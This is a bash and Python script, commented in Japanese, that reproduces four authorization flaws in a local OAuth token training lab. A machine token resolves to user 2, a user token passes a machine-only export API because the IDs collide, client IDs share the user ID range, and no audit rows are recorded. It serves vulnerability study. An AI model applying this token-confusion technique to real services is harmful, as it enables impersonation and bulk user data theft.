#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# トークンの発行はラボ内のモック（/oauth/token）だけを使い、架空のデモ資格情報だけを使う。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-48980}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-machine-token-lab" and d.get("seed")=="machine-token-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-machine-token-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

psql_su() {
  docker compose exec -T db psql -U postgres -d lab_tokens -v ON_ERROR_STOP=1 -t -A -c "$1"
}

audit_before="$(psql_su "SELECT count(*) FROM access_audit_logs;")"
if ! [[ "$audit_before" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read access_audit_logs (got '${audit_before}')" >&2
  exit 1
fi
export AUDIT_BEFORE="$audit_before"

echo "=== [1] Layer 1 & 3: machine token becomes user 2, user 2's token passes the machine-only API ==="
python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]


def call(method, path, bearer=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if bearer is not None:
        req.add_header("Authorization", f"Bearer {bearer}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode("utf-8") or "null")
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8")
        try:
            return e.code, json.loads(raw)
        except ValueError:
            return e.code, raw


def get_token(**form):
    st, body = call("POST", "/oauth/token", payload=form)
    if st != 200 or not isinstance(body, dict) or not isinstance(body.get("token"), str):
        sys.exit(f"FAIL: token mock refused {form.get('grant_type')} for client {form.get('client_id')}: {st} {body}")
    return body["token"]


C2 = {"client_id": "2", "client_secret": "lab-client-2-demo-secret"}

# 層1：クライアント 2 の client_credentials のトークン（利用者はいない）で、利用者用の API を呼ぶ
machine = get_token(grant_type="client_credentials", **C2)
st, me = call("GET", "/api/me", machine)
if st != 200 or not isinstance(me, dict) or me.get("id") != 2 or "LAB-NOTE-U2" not in str(me.get("private_note")):
    sys.exit(f"FAIL: expected the machine token of client 2 to be treated as user 2 on /api/me, got {st} {me}")
print(f"REPRODUCED Layer 1: client_credentials token of client 2 was treated as user id={me['id']} ({me['login']}); "
      f"private note visible: {me['private_note'][:16]}...")

# 正常系の確認：同じトークンは、マシン専用の API でも使える（本来の用途）
st, exp = call("GET", "/api/machine/user-export", machine)
if st != 200 or not isinstance(exp, dict) or not isinstance(exp.get("users"), list):
    sys.exit(f"FAIL: expected the machine token to work on the machine-only API, got {st} {exp}")

# 層3：利用者 2 がクライアント 2 経由でログインしたトークン（sub=2, aud=2）で、マシン専用の API を呼ぶ
user2 = get_token(grant_type="password", username="sato", password="lab-pass-sato", **C2)
st, exp = call("GET", "/api/machine/user-export", user2)
if st != 200 or not isinstance(exp, dict) or len(exp.get("users") or []) < 3:
    sys.exit(f"FAIL: expected user 2's own token to pass the machine-only API, got {st} {exp}")
print(f"REPRODUCED Layer 3: user 2's login token (sub == client id 2) passed the machine-only API; "
      f"{len(exp['users'])} users exported as if it were client {exp.get('client_id')}")

# 対照：ID が違う利用者 3 のトークン（sub=3, aud=2）はマシン専用の API で拒否される
user3 = get_token(grant_type="password", username="suzuki", password="lab-pass-suzuki", **C2)
st, exp = call("GET", "/api/machine/user-export", user3)
if st not in (401, 403):
    sys.exit(f"FAIL: expected user 3's token (sub != client id) to be refused by the machine-only API, got {st} {exp}")
print(f"  control: user 3's token (sub=3, aud=2) is refused by the machine-only API (HTTP {st})")
PY

echo "=== [2] Layer 2: a newly registered client gets an integer id from the same range as user ids ==="
clients_now="$(psql_su "SELECT count(*) FROM clients;")"
if [[ "$clients_now" != "2" ]]; then
  echo "ERROR: the lab is not in its initial state (clients=${clients_now}, expected 2). Run 'docker compose down -v' and 'docker compose up -d --build', then run this script again." >&2
  exit 1
fi
python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]


def call(method, path, bearer=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if bearer is not None:
        req.add_header("Authorization", f"Bearer {bearer}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode("utf-8") or "null")
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8")
        try:
            return e.code, json.loads(raw)
        except ValueError:
            return e.code, raw


st, body = call("POST", "/oauth/token", payload={"grant_type": "password", "client_id": "1",
                                                 "client_secret": "lab-client-1-demo-secret",
                                                 "username": "yamada", "password": "lab-pass-yamada"})
if st != 200:
    sys.exit(f"FAIL: admin (user 1) could not log in through client 1: {st} {body}")
admin = body["token"]

st, created = call("POST", "/api/admin/clients", admin, {"name": "新しい集計連携（再現用）", "grant_types": ["client_credentials"]})
if st != 201 or not isinstance(created, dict) or str(created.get("client_id")) != "3":
    sys.exit(f"FAIL: expected the new client to get the integer id 3 (same range as user ids), got {st} {created}")
print(f"REPRODUCED Layer 2: new client got id={created['client_id']!r}, the same value as user id 3")

st, body = call("POST", "/oauth/token", payload={"grant_type": "client_credentials",
                                                 "client_id": created["client_id"], "client_secret": created["client_secret"]})
if st != 200:
    sys.exit(f"FAIL: new client could not get a client_credentials token: {st} {body}")
st, me = call("GET", "/api/me", body["token"])
if st != 200 or not isinstance(me, dict) or me.get("id") != 3:
    sys.exit(f"FAIL: expected the new client's machine token to be treated as user 3, got {st} {me}")
print(f"  consequence: the new client's machine token is treated as user id=3 ({me['login']}) on /api/me")
PY

echo "=== [3] Layer 4: which kind of principal was used is not recorded ==="
audit_after="$(psql_su "SELECT count(*) FROM access_audit_logs;")"
if [[ "$audit_after" != "$audit_before" ]]; then
  echo "FAIL: expected 0 new audit rows on vulnerable main (before=${audit_before}, after=${audit_after})" >&2
  exit 1
fi
owner="$(psql_su "SELECT pg_get_userbyid(relowner) FROM pg_class WHERE oid = 'public.access_audit_logs'::regclass;")"
if [[ "$owner" != "lab_app" ]]; then
  echo "FAIL: expected access_audit_logs to be owned by the app role lab_app, got '${owner}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: API calls as user / machine left 0 new access_audit_logs rows; the app role owns the table (it could also rewrite records)"
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
